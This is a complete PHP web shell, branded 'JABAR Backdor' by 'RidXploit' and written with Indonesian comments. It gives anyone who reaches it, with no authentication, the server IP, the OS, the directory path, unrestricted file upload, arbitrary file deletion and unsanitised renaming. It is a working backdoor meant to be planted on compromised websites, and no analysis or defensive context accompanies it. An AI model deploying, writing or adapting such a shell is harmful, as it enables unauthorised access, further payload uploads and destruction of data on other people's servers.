<?php
// Mendapatkan IP server
$serverIP = $_SERVER['SERVER_ADDR'];

$os = PHP_OS;
$osType = stripos($os, 'win') === 0 ? 'Windows' : 'Linux';

// Menampilkan Path Direktori
$path = ".";
$realPath = realpath($path); // Mendapatkan jalur lengkap direktori
$formattedPath = str_replace(DIRECTORY_SEPARATOR, ' / ', $realPath);

// Menampilkan file yang ada di direktori
$files = array_diff(scandir($path), array('.', '..'));

// Proses upload file
if (isset($_FILES['upload'])) {
    $file = $_FILES['upload']['name'];
    if (move_uploaded_file($_FILES['upload']['tmp_name'], $path . '/' . $file)) {
        echo "<script>alert('File berhasil diunggah!');</script>";
    } else {
        echo "<script>alert('Gagal mengunggah file.');</script>";
    }
}

// Proses penghapusan file
if (isset($_POST['delete'])) {
    $file = $_POST['delete'];
    if (unlink($file)) {
        echo "<script>alert('File berhasil dihapus!');</script>";
    } else {
        echo "<script>alert('Gagal menghapus file.');</script>";
    }
}

// Proses penggantian nama file
if (isset($_POST['oldname']) && isset($_POST['newname'])) {
    $oldname = $_POST['oldname'];
    $newname = $_POST['newname'];
    if (rename($path . '/' . $oldname, $path . '/' . $newname)) {
        echo "<script>alert('Nama file berhasil diubah!');</script>";
    } else {
        echo "<script>alert('Gagal mengganti nama file.');</script>";
    }
}
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="icon" href="https://l.top4top.io/p_3260noinx4.jpg" type="image/x-icon">
    <meta name="description" content="JABAR ERROR SYSTEM NO SYSTEM IS SAFE.">
    <meta name="keywords" content="JABAR ERROR SYSTEM NO SYSTEM IS SAFE">
    <meta name="author" content="RidXploit">
    <meta property="og:image" content="https://l.top4top.io/p_3260noinx4.jpg">
    <meta property="og:title" content="JABAR ERROR SYSTEM">
    <meta property="og:description" content=" JABAR ERROR SYSTEM NO SYSTEM IS SAFE">
    <meta property="og:url" content="https://j.top4top.io/p_3258wdc3c5.png">
    <meta property="og:type" content="NO SYSTEM IS SAFE">
    <meta name="twitter:title" content="JABAR ERROR SYSTEM">
    <meta name="twitter:description" content=" backdor shell.">
    <meta name="twitter:image" content="https://l.top4top.io/p_3260noinx4.jpg">
    <title> JABAR Backdor</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            padding: 20px;
            background-color: black;
            color: white;
        }
        table {
            width: 100%;
            border-collapse: collapse;
            margin-bottom: 20px;
        }
        table, th, td {
            border: 1px solid #ddd;
        }
        th, td {
            padding: 8px;
            text-align: left;
        }
        .file-actions {
            text-align: right;
            display: flex;
            gap: 10px;
            justify-content: flex-end;
        }
        .file-actions form {
            margin: 0;
        }
        .file-actions input[type="submit"],
        .file-actions button {
            width: auto;
            padding: 5px 10px;
            border: none;
            color: white;
            cursor: pointer;
            border-radius: 5px;
        }
        input[type="submit"] {
            background-color: #f44336;
        }
        button.rename-btn {
            background-color: #4CAF50;
        }
        input[type="submit"]:hover, button.rename-btn:hover {
            opacity: 0.8;
        }
        input[type="text"], textarea {
            width: 100%;
            padding: 8px;
            margin: 5px 0;
        }
        textarea {
            height: 150px;
        }
       .header-logo {
          max-width: 100%;
          height: auto;
          vertical-align: middle;
          margin-right: 10px;
        }

        h1 {
            display: flex;
            align-items: center;
        }
        #rename-form {
            display: none;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <!-- Hanya menampilkan gambar tanpa teks -->
    <img src="https://l.top4top.io/p_3260noinx4.jpg" alt="Logo" class="header-logo">

    <!-- Informasi Server -->
    <p><strong>IP Server:</strong> <?php echo $serverIP; ?></p>
    <p><strong>Jenis OS:</strong> <?php echo $osType; ?></p>
    <p><strong>Path Direktori Saat Ini:</strong> <?php echo $formattedPath; ?></p> <!-- Menampilkan Path Direktori -->

    <!-- Form Upload -->
    <form action="" method="POST" enctype="multipart/form-data">
        <input type="file" name="upload" required />
        <input type="submit" value="Upload" style="background-color: #2196F3;" />
    </form>

    <!-- Daftar File -->
    <table>
        <thead>
            <tr>
                <th>Nama File</th>
                <th>Ukuran</th>
                <th>Aksi</th>
            </tr>
        </thead>
        <tbody>
            <?php foreach ($files as $file): ?>
                <tr>
                    <td><?php echo htmlspecialchars($file); ?></td>
                    <td>
                        <?php
                            $filePath = $path . '/' . $file;
                            echo is_file($filePath) ? number_format(filesize($filePath) / 1024, 2) . ' KB' : 'Folder';
                        ?>
                    </td>
                    <td class="file-actions">
                        <?php if (is_file($filePath)): ?>
                            <!-- Tombol Delete -->
                            <form action="" method="POST" style="display:inline;">
                                <input type="hidden" name="delete" value="<?php echo htmlspecialchars($filePath); ?>" />
                                <input type="submit" value="Delete" />
                            </form>

                            <!-- Tombol Rename -->
                            <button type="button" class="rename-btn" onclick="showRenameForm('<?php echo htmlspecialchars($file); ?>')">Rename</button>
                        <?php endif; ?>
                    </td>
                </tr>
            <?php endforeach; ?>
        </tbody>
    </table>

    <!-- Form Rename -->
    <div id="rename-form">
        <h3>Ganti Nama File</h3>
        <form action="" method="POST">
            <input type="hidden" name="oldname" id="oldname" />
            <input type="text" name="newname" placeholder="Masukkan nama file baru" required />
            <input type="submit" value="Ganti Nama" style="background-color: #FF9800;" />
        </form>
    </div>

    <script>
        // Fungsi untuk menampilkan form rename
        function showRenameForm(fileName) {
            const form = document.getElementById('rename-form');
            document.getElementById('oldname').value = fileName;
            form.style.display = 'block';
        }
    </script>
</body>
</html>
